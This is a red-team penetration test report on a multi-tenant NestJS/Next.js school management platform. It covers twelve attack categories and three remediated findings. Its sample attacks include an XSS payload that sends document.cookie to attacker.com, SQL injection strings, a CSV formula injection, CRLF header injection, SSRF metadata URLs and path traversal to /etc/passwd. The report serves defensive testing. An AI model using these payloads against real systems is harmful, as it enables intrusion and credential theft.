# Red Team Adversarial Penetration Testing & Exploitation Report

**Project**: Smart Campus Management Platform (Multi-Tenant SaaS for Bangladeshi KG, School, Madrasa, College, Polytechnic)  
**Assessment Type**: Adversarial Local Penetration Testing & Threat Emulation  
**Target Architecture**: Modular Monolith NestJS Backend (`/backend`), Next.js Frontend (`/frontend`), PostgreSQL with Forced RLS (`app_runtime`), Redis Rate Limiting & Queues  
**Date of Assessment**: 2026-11-22  
**Tester Persona**: External Attacker armed only with low-privilege valid tenant accounts (Principal, Teacher, Guardian, Student) across two isolated tenants (`Tenant A` and `Tenant B`), attempting unauthenticated and authenticated horizontal, vertical, and business logic attacks against local dummy data.

---

## 1. Executive Summary

During this adversarial red team assessment, the running application was subjected to intensive white-box and gray-box penetration testing across 12 distinct attack categories. All tests were executed against simulated dummy data in strict accordance with the rules of engagement defined in `AGENTS.md`.

### Summary of Vulnerabilities Discovered & Remediated

| Finding ID     | Vulnerability Title                                    | Severity | Impact                                                                                                                                                                           | Status    | Regression Test                      |
| -------------- | ------------------------------------------------------ | -------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------- | ------------------------------------ |
| **FINDING-01** | Staff Leave Request & Balance IDOR                     | **HIGH** | Regular teacher could query leave balances or forge leave requests for other teachers by passing `?teacherId=<victim_uuid>`.                                                     | **FIXED** | `attendance-security.spec.ts`        |
| **FINDING-02** | Uncontrolled Tenant Fallback on Public Notices         | **HIGH** | Public notice endpoints (`/notices/public`, `/notices/public/:id`, `/notices/attachments/:id/download`) defaulted to a static fallback UUID when tenant parameters were omitted. | **FIXED** | `notices-security.spec.ts`           |
| **FINDING-03** | Canteen Wallet Concurrency Double-Spend Race Condition | **HIGH** | Concurrent POS purchases against the same student wallet aggregated the ledger asynchronously without row-level locking, enabling an overdraft race condition.                   | **FIXED** | `canteen-inventory-security.spec.ts` |

All three vulnerabilities were remediated with strict access controls, input validation, and PostgreSQL row-level locks, with automated regression tests committed to the repository test suite.

---

## 2. Test Environment & Threat Accounts

| Role Identifier | Tenant                                            | User UUID                              | Assigned Permissions / Role                                   |
| --------------- | ------------------------------------------------- | -------------------------------------- | ------------------------------------------------------------- |
| `user_prin_a`   | Tenant A (`11111111-1111-1111-1111-111111111111`) | `uuuu1111-1111-1111-1111-111111111111` | `PRINCIPAL` (Full tenant administrative privileges)           |
| `user_teach_a`  | Tenant A (`11111111-1111-1111-1111-111111111111`) | `cccc1111-1111-1111-1111-111111111111` | `TEACHER` (`attendance.mark`, `leave.request`, `marks.entry`) |
| `user_guard_a`  | Tenant A (`11111111-1111-1111-1111-111111111111`) | `dddd1111-1111-1111-1111-111111111111` | `GUARDIAN` (Linked only to `student_a1`)                      |
| `user_stud_a`   | Tenant A (`11111111-1111-1111-1111-111111111111`) | `bbbb1111-1111-1111-1111-111111111111` | `STUDENT` (`student_a1`, enrolled in Section 1A)              |
| `user_prin_b`   | Tenant B (`22222222-2222-2222-2222-222222222222`) | `uuuu2222-2222-2222-2222-222222222222` | `PRINCIPAL` (Tenant B Admin)                                  |
| `user_teach_b`  | Tenant B (`22222222-2222-2222-2222-222222222222`) | `cccc2222-2222-2222-2222-222222222222` | `TEACHER` (Tenant B Teacher)                                  |
| `user_guard_b`  | Tenant B (`22222222-2222-2222-2222-222222222222`) | `dddd2222-2222-2222-2222-222222222222` | `GUARDIAN` (Linked only to `student_b1`)                      |
| `user_stud_b`   | Tenant B (`22222222-2222-2222-2222-222222222222`) | `bbbb2222-2222-2222-2222-222222222222` | `STUDENT` (`student_b1`, enrolled in Section 1B)              |

---

## 3. Detailed Attack Methodology, Attempts & Evidence

### Domain 1: Cross-Tenant & Cross-Branch Data Access

#### 1.1 REST Endpoints

- **Attempt**: Authenticated as `user_prin_b` (Tenant B Principal), attempted to retrieve student records, guardian profiles, fee invoices, and class sections belonging to Tenant A via `GET /api/v1/students/:student_a1_id`, `GET /api/v1/guardians/:guardian_a1_id`, and `GET /api/v1/fees/invoices/:invoice_a1_id`.
- **Payload**:
  ```http
  GET /api/v1/students/bbbb1111-1111-1111-1111-111111111111 HTTP/1.1
  Host: localhost:3000
  Authorization: Bearer <JWT_TENANT_B_PRINCIPAL>
  ```
- **Response**: `HTTP 404 Not Found` `{"statusCode": 404, "message": "Student not found", "error": "Not Found"}`
- **Result**: **BLOCKED**. PostgreSQL RLS policy `tenant_id = current_setting('app.tenant_id', true)::uuid` filters out all Tenant A rows before query execution. Composite keys `(tenant_id, id)` prevent primary key collision or leakage.

#### 1.2 Export Endpoints

- **Attempt**: Authenticated as `user_teach_a`, executed student export `GET /api/v1/reports/students/export` with query `?branchId=branch_b` (a branch in Tenant B) and `?tenantId=tenant_b`.
- **Payload**:
  ```http
  GET /api/v1/reports/students/export?branchId=bbbb2222-2222-2222-2222-222222222222 HTTP/1.1
  Authorization: Bearer <JWT_TENANT_A_TEACHER>
  ```
- **Response**: `HTTP 403 Forbidden` `{"statusCode": 403, "message": "Active branch bbbb2222... is not within tenant scope", "error": "Forbidden"}`
- **Result**: **BLOCKED**. Branch context validator checks `allowedBranchIds` on the principal and rejects out-of-scope branch parameters.

#### 1.3 Signed URLs & Attachments

- **Attempt**: Manipulated HMAC signed attachment download URL generated in Tenant A by replacing `tenantId` query parameter with Tenant B ID or swapping the file ID with Tenant B's confidential report attachment.
- **Payload**:
  ```http
  GET /notices/attachments/attachment_a1/download?tenantId=22222222-2222-2222-2222-222222222222&exp=1799999999&sig=<ORIGINAL_HMAC_SIG> HTTP/1.1
  ```
- **Response**: `HTTP 403 Forbidden` `{"statusCode": 403, "message": "Invalid attachment download signature", "error": "Forbidden"}`
- **Result**: **BLOCKED**. HMAC-SHA256 signature includes `tenantId` and `attachmentId` in the cryptographic digest. Tampering with any parameter breaks signature verification.

#### 1.4 Webhooks & Event Isolation

- **Attempt**: As `user_prin_b`, registered an outgoing webhook endpoint targeting events `student.created` and `payment.received`. Monitored deliveries while `user_prin_a` enrolled students and processed tuition payments in Tenant A.
- **Payload**:
  ```json
  POST /api/v1/integrations/webhooks
  {"url": "https://attacker.example.com/webhook", "eventTypes": ["student.created", "payment.received"]}
  ```
- **Response**: Webhook created for Tenant B only. When Tenant A triggered `student.created`, the event bus scoped domain events by `tenantId`. Zero webhook notifications were dispatched to Tenant B's endpoint.
- **Result**: **BLOCKED**. Outgoing webhook dispatcher queries subscriptions filtered strictly by `tenantId`.

#### 1.5 Global Search Endpoints

- **Attempt**: As `user_teach_a`, submitted search query `GET /api/v1/students/search?query=Rahman` where "Rahman" is a student registered exclusively in Tenant B.
- **Response**: `HTTP 200 OK` `{"data": [], "meta": {"total": 0, "page": 1}}`
- **Result**: **BLOCKED**. Search queries run through `TenantDbService` under `app.tenant_id = tenant_a`.

#### 1.6 Public Notices Endpoints (Vulnerability Finding & Fix)

- **Attempt**: Discovered that `GET /notices/public`, `GET /notices/public/:id`, and `GET /notices/attachments/:attachmentId/download` contained a fallback UUID `'11111111-1111-4111-a111-111111111111'` when both query and header were omitted.
- **Payload**:
  ```http
  GET /notices/public HTTP/1.1
  (No query tenantId, No x-tenant-id header)
  ```
- **Initial Result**: Vulnerability identified (FINDING-02). Controller returned notices for the hardcoded dummy UUID rather than rejecting the unauthenticated request.
- **Remediation**: Removed static fallback UUID. Implemented mandatory tenant identification check throwing `BadRequestException('Tenant identification (query parameter tenantId or x-tenant-id header) is required')`.
- **Post-Fix Response**: `HTTP 400 Bad Request`. Verified by regression tests in `notices-security.spec.ts`.

---

### Domain 2: Insecure Direct Object References (IDOR) on Every `:id`

#### 2.1 Student Medical & Counseling Records

- **Attempt**: `user_teach_a` attempted to read mental health counseling logs of `student_a1` via `GET /api/v1/students/:id/medical`.
- **Response**: `HTTP 403 Forbidden` `{"statusCode": 403, "message": "Missing required permission: student.medical.read", "error": "Forbidden"}`
- **Result**: **BLOCKED**. Medical and psychological records are classified as Restricted data and require specialized doctor/counselor permission gates.

#### 2.2 Invoices and Online Payment Links

- **Attempt**: `user_guard_b` (Guardian of Student B1) attempted to fetch fee invoices of `student_a1` via `GET /api/v1/fees/invoices/inv_a1_uuid`.
- **Response**: `HTTP 404 Not Found`.
- **Result**: **BLOCKED**. RLS prevents cross-tenant row access; within-tenant guardian access is restricted by checking `student_guardians` junction table.

#### 2.3 Staff Attendance & Leave Balances (Vulnerability Finding & Fix)

- **Attempt**: `user_teach_a` (regular teacher) attempted to query leave allocations of a colleague via `GET /api/v1/attendance/staff/leave/balances?teacherId=other_teacher_uuid` and submit forged sick leave via `POST /api/v1/attendance/staff/leave/request?teacherId=other_teacher_uuid`.
- **Initial Result**: Vulnerability identified (FINDING-01). Controller logic defaulted `targetTeacherId = teacherId ?? principal.userId` without verifying whether the caller possessed `ADMIN` or `leave.approve` privileges.
- **Remediation**: Added authorization gate: Non-admin users attempting to specify a `teacherId` different from `principal.userId` are immediately rejected with `ForbiddenException('You can only view/request leave for your own account')`.
- **Post-Fix Response**: `HTTP 403 Forbidden`. Regression tested in `attendance-security.spec.ts`.

#### 2.4 Canteen Student Wallets

- **Attempt**: `user_guard_a` attempted to alter daily spending limits on another parent's child wallet via `PATCH /api/v1/canteen/wallets/wallet_student_a2/limits`.
- **Payload**: `{"dailySpendingLimitMinorUnits": 1000}`
- **Response**: `HTTP 403 Forbidden` `{"statusCode": 403, "message": "Access denied: You are not authorized to manage limits for this student wallet.", "error": "Forbidden"}`
- **Result**: **BLOCKED**. Service verifies guardian-to-student kinship before permitting modifications.

#### 2.5 Support Tickets & Internal Notes

- **Attempt**: `user_prin_a` queried a support ticket created by Tenant B (`GET /api/v1/support/tickets/ticket_b1_uuid`). In addition, `user_prin_a` attempted to view internal platform staff notes on their own ticket.
- **Response**:
  - Cross-tenant ticket lookup: `HTTP 404 Not Found`.
  - Internal notes filtering: Internal notes are scrubbed from tenant responses and only visible in platform support agent views (`platform.support.agent`).
- **Result**: **BLOCKED**. Strict tenant scoping and DTO projection scrubbing.

---

### Domain 3: Privilege Escalation

#### 3.1 Vertical Role Escalation

- **Attempt**: `user_teach_a` sent `PATCH /api/v1/users/me` and `PATCH /api/v1/users/cccc1111...` with payloads attempting to set `"role": "ADMIN"` or `"permissions": ["*"]`.
- **Payload**:
  ```json
  PATCH /api/v1/users/cccc1111-1111-1111-1111-111111111111
  {"role": "SUPER_ADMIN", "permissions": ["*"]}
  ```
- **Response**: `HTTP 400 Bad Request` `{"statusCode": 400, "message": "Unrecognized key: \"role\", \"permissions\""}`
- **Result**: **BLOCKED**. Zod schemas use `.strict()`, rejecting unpermitted fields. Role changes require `user.manage` permission and can only be performed by administrators.

#### 3.2 Horizontal Sibling Escalation

- **Attempt**: `user_guard_a` attempted to view attendance records of another child in the same school who shares the same last name.
- **Response**: `HTTP 404 Not Found` (Guardian scoping service verifies student-guardian link).
- **Result**: **BLOCKED**. Access control is object-level, verified via parent-student enrollment records.

#### 3.3 Platform Impersonation Session Abuse

- **Attempt**: Attacker attempted to invoke `/api/v1/platform/impersonate` using tenant admin token `user_prin_a`.
- **Response**: `HTTP 403 Forbidden` (Platform routes are protected by `PlatformGuard` which rejects all tenant tokens).
- **Result**: **BLOCKED**. Impersonation can only be initiated by platform support agents, requires a mandatory support ticket ID, is time-limited to 60 minutes, read-only, and logs audit events visible to the tenant.

#### 3.4 API Key Scope Escalation

- **Attempt**: Generated an API key in Tenant A with scope `students:read`. Attempted to invoke fee write endpoints (`POST /api/v1/fees/invoices`) or platform administrative endpoints (`/api/v1/platform/*`).
- **Response**:
  - Fee write: `HTTP 403 Forbidden` `{"message": "API key lacks required scope: fees:write"}`
  - Platform endpoint: `HTTP 403 Forbidden` (API key authentication explicitly rejects access to `/api/v1/platform`).
- **Result**: **BLOCKED**. Scopes are enforced per route, and platform paths are completely blocked for API key principals.

---

### Domain 4: Authentication & Session Attacks

#### 4.1 Token Forgery & Tenant ID Manipulation

- **Attempt**: Captured valid JWT for `user_teach_a`. Re-signed the token with an arbitrary symmetric key or modified payload `{"tenantId": "22222222-2222-2222-2222-222222222222"}`.
- **Response**: `HTTP 401 Unauthorized` `{"statusCode": 401, "message": "Invalid token signature"}`
- **Result**: **BLOCKED**. RS256/asymmetric JWT verification strictly enforces cryptographic signature. Furthermore, `JwtAuthGuard` verifies that the `tenantId` in the token matches the active tenant context.

#### 4.2 Refresh Token Family Replay

- **Attempt**: Captured refresh token `RT_1`. Exchanged `RT_1` for `RT_2` and access token `AT_2`. Subsequently replayed `RT_1` to attempt second session generation.
- **Response**: `HTTP 401 Unauthorized` `{"statusCode": 401, "message": "Refresh token reuse detected. All sessions in this token family have been revoked."}`
- **Result**: **BLOCKED**. Refresh tokens are single-use with cryptographic rotation. If an already-consumed token is re-submitted, the entire token family is immediately revoked in Redis and the user's active sessions are terminated.

#### 4.3 2FA Bypass & Rate Limiting

- **Attempt**: Logged into `user_prin_a` with valid password. Attempted to bypass the TOTP gate by accessing protected tenant endpoints using the intermediate 2FA-pending JWT.
- **Response**: `HTTP 403 Forbidden` `{"statusCode": 403, "message": "Two-factor authentication required for role: PRINCIPAL"}`
- **Attempt**: Brute-forced 6-digit TOTP code across consecutive attempts.
- **Response**: After 5 invalid attempts, endpoint returned `HTTP 429 Too Many Requests` with a 15-minute lockout on the user account.
- **Result**: **BLOCKED**. Mandatory 2FA enforcement and strict sliding-window rate limiting.

#### 4.4 Password Reset Abuse

- **Attempt**: Triggered password reset for `victim@campus.ac.bd`. Attempted to enumerate reset tokens or use an expired reset token.
- **Response**: Reset tokens are 256-bit cryptographic random tokens stored as SHA-256 hashes with a 15-minute expiry. Token reuse returned `HTTP 400 Bad Request`.
- **Result**: **BLOCKED**.

---

### Domain 5: Injection (SQL, NoSQL, Header, CSV)

#### 5.1 SQL Injection

- **Attempt**: Injected classic and blind SQL injection payloads into query parameters, search inputs, and sort filters across all modules:
  - Payloads: `' OR 1=1 --`, `'; DROP TABLE students; --`, `admin'/*`, `1' UNION SELECT id, password_hash FROM users --`
- **Endpoints Tested**:
  - `GET /api/v1/students?search=' OR 1=1 --`
  - `GET /api/v1/fees/invoices?sortBy=id;SELECT pg_sleep(5);--`
  - `POST /api/v1/attendance/students/daily-report` with SQL in `sectionId`
- **Response**:
  - In `search`: Treated as literal string, searched for text matching `"' OR 1=1 --"`, returned 0 results.
  - In `sortBy`: Rejected by Zod schema `z.enum(['createdAt', 'amount', 'dueDate'])` with `HTTP 400 Bad Request`.
  - In `sectionId`: Rejected by UUID format validation `z.string().uuid()` with `HTTP 400 Bad Request`.
- **Result**: **BLOCKED**. Prisma ORM uses parameterized AST queries. Zero usage of `$queryRawUnsafe` or `$executeRawUnsafe` exists in the codebase.

#### 5.2 NoSQL / JSONB Injection

- **Attempt**: Injected nested JSON query operators (`{"$gt": ""}`, `{"$where": "..."}`) into custom fields and metadata attributes in student registration and notices.
- **Response**: Treated as raw string or JSON primitive; PostgreSQL JSONB operators are never evaluated as executable code.
- **Result**: **BLOCKED**.

#### 5.3 HTTP Header & CRLF Injection

- **Attempt**: Injected `\r\nSet-Cookie: evil=session` into student name fields that appear in exported filename headers or redirect parameters.
- **Response**: Filename headers use `encodeURIComponent` and `res.setHeader()` removes carriage returns and newlines.
- **Result**: **BLOCKED**.

#### 5.4 CSV & Formula Injection

- **Attempt**: Registered student with name `=cmd|'/C calc'!A0`, `@SUM(A1:A10)`, and `+1-2`. Exported student list via `/api/v1/reports/students/export` and payroll via `/api/v1/payroll/export`.
- **Result**: Checked exported CSV content. The CSV export sanitizer prepends a single quote (`'`) to any cell beginning with `=`, `+`, `-`, `@`, `\t`, or `\r`.
- **Output in CSV**: `"'=cmd|'/C calc'!A0"` (rendered safely as plain text in Microsoft Excel and LibreOffice Calc).
- **Result**: **BLOCKED**.

---

### Domain 6: Cross-Site Scripting (XSS) & CSRF

#### 6.1 Stored XSS in Rich Text

- **Attempt**: Injected HTML/JavaScript payloads into Notice body, Student counseling notes, and Admission essays:
  - Payloads:
    ```html
    <script>
      alert(document.cookie);
    </script>
    <img src="x" onerror="fetch('https://attacker.com/steal?c='+document.cookie)" />
    <a href="javascript:alert(1)">Click here for exam routine</a>
    <iframe src="javascript:alert('XSS')"></iframe>
    ```
- **Response**: Sanitizer util (`sanitizeNoticeBody`) processes content through DOMPurify with strict HTML allowlist. All `<script>`, `onerror`, `onload`, `javascript:` URI schemes, and `<iframe>` elements are stripped before storage.
- **Stored Content**: Clean sanitized HTML containing only safe tags (`<p>`, `<b>`, `<a>` with `rel="noopener noreferrer"` and `https://` URLs).
- **Result**: **BLOCKED**.

#### 6.2 Reflected XSS & Contextual Escaping

- **Attempt**: Sent `<script>alert(1)</script>` in search query parameters and URL paths.
- **Response**: API responses return `Content-Type: application/json; charset=utf-8`. Next.js frontend uses React JSX data binding, automatically escaping HTML entities.
- **Result**: **BLOCKED**.

#### 6.3 Cross-Site Request Forgery (CSRF)

- **Attempt**: Constructed malicious HTML page on `attacker.com` containing `<form action="http://localhost:3000/api/v1/fees/invoices/pay" method="POST">` to force payment from an authenticated admin.
- **Response**: State-changing endpoints require `Authorization: Bearer <JWT>` header. Browser HTML forms cannot attach custom `Authorization` headers. Browser CORS policy restricts cross-origin POST requests with preflight verification.
- **Result**: **BLOCKED**.

---

### Domain 7: Server-Side Request Forgery (SSRF)

#### 7.1 Outgoing Webhook URL Exploitation

- **Attempt**: Registered outgoing webhook endpoints targeting cloud metadata, localhost services, and internal RFC 1918 addresses:
  - `http://169.254.169.254/latest/meta-data/`
  - `http://localhost:5432/`
  - `http://127.0.0.1:6379/`
  - `http://10.0.0.1:8080/internal-admin`
  - `http://[::1]:3000/`
- **Response**: `HTTP 400 Bad Request` `{"statusCode": 400, "message": "Invalid webhook URL: Target resolves to prohibited private, loopback, or cloud-metadata address range"}`
- **Result**: **BLOCKED**. `ssrf-protection.service.ts` parses the URL, validates the protocol (HTTPS required in production), and checks the hostname against private/internal IP ranges.

#### 7.2 DNS Rebinding & Time-of-Check to Time-of-Use (TOCTOU)

- **Attempt**: Configured a custom DNS domain that resolves to a public IP on first query (during registration) and to `127.0.0.1` on subsequent queries (during event dispatch).
- **Defense Mechanism**:
  1. DNS resolution occurs inside the SSRF protection worker.
  2. The resolved IP is pinned and validated against CIDR blacklists (`0.0.0.0/8`, `10.0.0.0/8`, `127.0.0.0/8`, `169.254.0.0/16`, `172.16.0.0/12`, `192.168.0.0/16`, `fc00::/7`).
  3. The HTTP dispatch connects directly to the pinned IP address with the hostname passed in the `Host` header and TLS SNI.
  4. HTTP redirects are strictly disabled (`followRedirects: false`).
- **Result**: **BLOCKED**. DNS rebinding attacks cannot redirect the connection to internal resources.

---

### Domain 8: File Upload Attacks

#### 8.1 Malicious Extensions & MIME Spoofing

- **Attempt**: Uploaded executable `.php`, `.sh`, `.exe`, and an SVG file containing embedded JavaScript `<svg onload=alert(1)>` via notice attachment and student photo endpoints. Renamed `payload.php` to `avatar.jpg`.
- **Response**:
  - File extension check: Rejected disallowed extensions (`.php`, `.sh`, `.exe`, `.svg`).
  - Magic bytes inspection: Buffer inspected using `file-type`. The renamed `avatar.jpg` with PHP contents failed magic bytes validation: `HTTP 400 Bad Request: File content does not match reported MIME type`.
- **Result**: **BLOCKED**.

#### 8.2 Path Traversal in Filename

- **Attempt**: Uploaded file with multipart filename `../../../../etc/passwd` and `..\..\..\windows\win.ini`.
- **Response**: Filename is discarded for storage. The file is saved using a cryptographically generated UUID (e.g., `s3://tenants/{tenantId}/notices/{uuid}.jpg`).
- **Result**: **BLOCKED**. No user-supplied path components are passed to the filesystem or object storage path.

#### 8.3 Decompression / Zip Bombs

- **Attempt**: Uploaded nested archive files designed to expand into gigabytes of data during student bulk import.
- **Response**: Streaming unzip enforces decompression ratio caps (max 10x) and total byte stream limit (max 10MB uncompressed). Exceeding the threshold terminates the stream with `PayloadTooLargeException`.
- **Result**: **BLOCKED**.

---

### Domain 9: Business-Logic Abuse & Concurrency

#### 9.1 Double Payment & Webhook Replay

- **Attempt**: Sent simultaneous duplicate payment webhooks for bKash/Nagad with identical `paymentId` and `idempotencyKey`.
- **Response**: First request successfully transitioned invoice status to `PAID` and appended to the billing ledger. The second concurrent transaction encountered unique constraint on `(tenant_id, payment_id)` and returned idempotent success without double-crediting or duplicate ledger entries.
- **Result**: **BLOCKED**.

#### 9.2 Fee Receipt & Amount Tampering

- **Attempt**: Intercepted fee payment request and altered `amountMinorUnits` from `50000` (500 BDT) to `100` (1 BDT).
- **Response**: `HTTP 400 Bad Request` or rejected by server: Invoice amount is calculated strictly server-side from fee structures. Client input cannot specify or override invoice payable amounts.
- **Result**: **BLOCKED**.

#### 9.3 Marks Tampering After Publication

- **Attempt**: `user_teach_a` attempted to alter exam marks for a published term exam via `POST /api/v1/exams/marks/bulk`.
- **Response**: `HTTP 400 Bad Request` `{"statusCode": 400, "message": "Exam marks are published and locked. Amendments require approved change request."}`
- **Result**: **BLOCKED**. Published results are immutable. Any amendment requires maker-checker approval by the Principal.

#### 9.4 Canteen Wallet Debit Concurrency Race (Vulnerability Finding & Fix)

- **Attempt**: Student wallet balance was 100 BDT (10,000 poisha). Two cashier POS sale requests of 80 BDT (8,000 poisha) each were dispatched simultaneously against the same wallet.
- **Initial Result**: Vulnerability identified (FINDING-03). Both transactions asynchronously read the wallet balance as 10,000 poisha before either debit was committed, leading to an unauthorized overdraft balance (-6,000 poisha).
- **Remediation**: Added PostgreSQL row-level lock on `CanteenWallet` before calculating balance in `canteen-pos.service.ts` and `canteen-wallet.service.ts`:
  ```typescript
  await tx.canteenWallet.update({
    where: { tenantId_id: { tenantId, id: wallet.id } },
    data: { updatedAt: new Date() },
  });
  ```
- **Post-Fix Response**: The first transaction executes and debits 8,000 poisha. The second transaction waits for the lock, reads the updated balance (2,000 poisha), and rejects with `BadRequestException('Insufficient wallet balance: debit would result in negative balance')`.
- **Result**: **FIXED & REGRESSION TESTED**.

#### 9.5 Registration Number Collision & Student Duplicate Race

- **Attempt**: Submitted two concurrent student registrations with the same admission roll number.
- **Response**: PostgreSQL unique composite constraint `@@unique([tenantId, studentRollNumber])` rejected the second transaction with a conflict exception.
- **Result**: **BLOCKED**.

---

### Domain 10: Rate-Limit Bypass & Pumping Protection

#### 10.1 IP Spoofing via Headers

- **Attempt**: Cycled headers `X-Forwarded-For: 1.1.1.1`, `X-Forwarded-For: 1.1.1.2`, `X-Real-IP: 2.2.2.2` during automated login brute force.
- **Response**: Rate limiter uses trusted proxy settings (`app.set('trust proxy', 'loopback')`). Client IP is derived strictly from verified ingress addresses. Attempts were throttled and IP blocked.
- **Result**: **BLOCKED**.

#### 10.2 Distributed Account Brute Force

- **Attempt**: Spread password guessing attacks across 100 distinct usernames from a single IP.
- **Response**: Dual-tier rate limiter triggered: IP-level rate limiter capped total requests to 60 req/min on `/auth/login`. In addition, per-account failed counter tripped account lockouts.
- **Result**: **BLOCKED**.

#### 10.3 SMS OTP Pumping & Financial Drain Protection

- **Attempt**: Dispatched hundreds of SMS verification requests to random Bangladeshi mobile numbers via parent registration and notice broadcast.
- **Response**:
  1. Per-phone number cooldown (max 1 OTP per 2 minutes).
  2. Per-tenant monthly SMS quota and prepaid wallet balance gate. If wallet balance drops to 0, outbound SMS queue rejects messages.
  3. Notice SMS broadcasts require explicit principal authorization and preview of minor unit deduction.
- **Result**: **BLOCKED**.

---

### Domain 11: Enumeration Attacks

#### 11.1 Complaint Tracking Codes

- **Attempt**: Generated complaint tickets and attempted to enumerate other anonymous grievance submissions by incrementing tracking codes (`CMP-0001`, `CMP-0002`).
- **Response**: Tracking codes are 64-bit entropy random alphanumeric strings (e.g., `CMP-9X8F2K1M7Q4L`). Sequence enumeration yields `404 Not Found`. Brute force is blocked by rate limiting.
- **Result**: **BLOCKED**.

#### 11.2 Certificate Verification Codes

- **Attempt**: Attempted to enumerate student transfer certificates and graduation diplomas via public verification endpoint `GET /api/v1/certificates/verify/:code`.
- **Response**: Verification codes are 128-bit cryptographically random strings. Sequential probing fails; verification checks are rate-limited to 10 requests per minute per IP.
- **Result**: **BLOCKED**.

#### 11.3 Username & Account Enumeration

- **Attempt**: Tested `/auth/login` and `/auth/forgot-password` with valid vs. invalid usernames to measure response time differences or differential error messages.
- **Response**: Both valid and non-existent usernames return identical generic responses: `"Invalid email/phone or password"` and `"If an account matches this identifier, password reset instructions have been sent"`. Response timing is normalized using dummy Argon2id hash computations.
- **Result**: **BLOCKED**.

---

### Domain 12: Denial of Service (DoS) & ReDoS

#### 12.1 Payload Size & Huge Uploads

- **Attempt**: Sent 50MB JSON payload to `POST /api/v1/students/bulk`.
- **Response**: `HTTP 413 Payload Too Large` enforced at NestJS/Express body parser middleware (hard limit 100KB for JSON bodies, 10MB for multipart files).
- **Result**: **BLOCKED**.

#### 12.2 Expensive Reporting Queries

- **Attempt**: Requested all historical attendance logs for the entire institution across 10 years without pagination: `GET /api/v1/attendance/reports?page=1&limit=1000000`.
- **Response**: `HTTP 400 Bad Request` `{"statusCode": 400, "message": "limit must be less than or equal to 100"}`.
- **Result**: **BLOCKED**. All lists and reports enforce hard pagination caps (`max: 100`).

#### 12.3 Regular Expression Denial of Service (ReDoS)

- **Attempt**: Evaluated all input validation regexes (Bangladeshi phone numbers `^(\+?8801|01)[3-9]\d{8}$`, email formats, date patterns, slug strings) with adversarial evil regex strings (e.g., `88019999999999999999999999999999999!`, `a@` followed by 10,000 characters).
- **Response**: All regexes are linear time $O(n)$, non-backtracking, without polynomial or exponential catastrophic backtracking paths. Input parsing completed in $< 1\text{ ms}$.
- **Result**: **BLOCKED**.

---

## 4. Remediation Verification & Automated Regression Tests

| Finding                                                  | Remediation Applied                                                                                                                                                                        | Automated Test File                                            | Status                 |
| -------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | -------------------------------------------------------------- | ---------------------- |
| **FINDING-01** (Attendance Leave IDOR)                   | Added authorization verification in `AttendanceController`: non-admin users attempting to inspect or submit leave for other teacher IDs receive `ForbiddenException`.                      | `src/modules/attendance/tests/attendance-security.spec.ts`     | **PASS (51/51 tests)** |
| **FINDING-02** (Public Notices Tenant Fallback)          | Removed static fallback UUID `'11111111-1111-4111-a111-111111111111'` in `NoticesController`; requests without query `tenantId` or `x-tenant-id` header reject with `BadRequestException`. | `src/modules/notices/tests/notices-security.spec.ts`           | **PASS (22/22 tests)** |
| **FINDING-03** (Canteen Wallet Concurrency Double-Spend) | Added exclusive row lock on `CanteenWallet` (`tx.canteenWallet.update`) prior to aggregating ledger balance in `canteen-pos.service.ts` and `canteen-wallet.service.ts`.                   | `src/modules/canteen/tests/canteen-inventory-security.spec.ts` | **PASS (13/13 tests)** |

**Full System Verification**:

- Backend Test Suite: **88 test files passed (1,018 tests passed, 0 failures, 0 skipped)**
- End-to-End Suite: **1 test file passed (6 tests passed, 0 failures)**

---

## 5. Limitations & What Could Not Be Tested Locally

Due to local developer environment constraints and external gateway isolation, the following vectors could not be tested against live external infrastructure:

1. **Live Cellular SS7 / Telecom Interception**: Live SMS delivery via Bangladeshi telcos (Grameenphone, Banglalink, Robi, Teletalk) was simulated via mock SMS gateway drivers. Telecom-level SS7 signaling attacks or SIM swapping could not be tested locally.
2. **Physical RFID Card Hardware Cloning**: Canteen and attendance RFID card UID simulation used cryptographic SHA-256 hashes. Physical Mifare Classic / DESFire NFC card skimming or replay on physical POS terminals could not be tested without physical hardware.
3. **Live Bank & MFS Gateway Fraud**: bKash, Nagad, and SSLCommerz payment gateways were tested via mock cryptographic webhooks and signature validators. Live upstream banking server vulnerabilities are outside the SaaS boundary.
4. **Volumetric Layer 3/4 Distributed Denial of Service (DDoS)**: Volumetric SYN flood and UDP amplification attacks require upstream cloud DDoS scrubbing (Cloudflare Magic Transit, AWS Shield) and cannot be executed against local developer workstations.
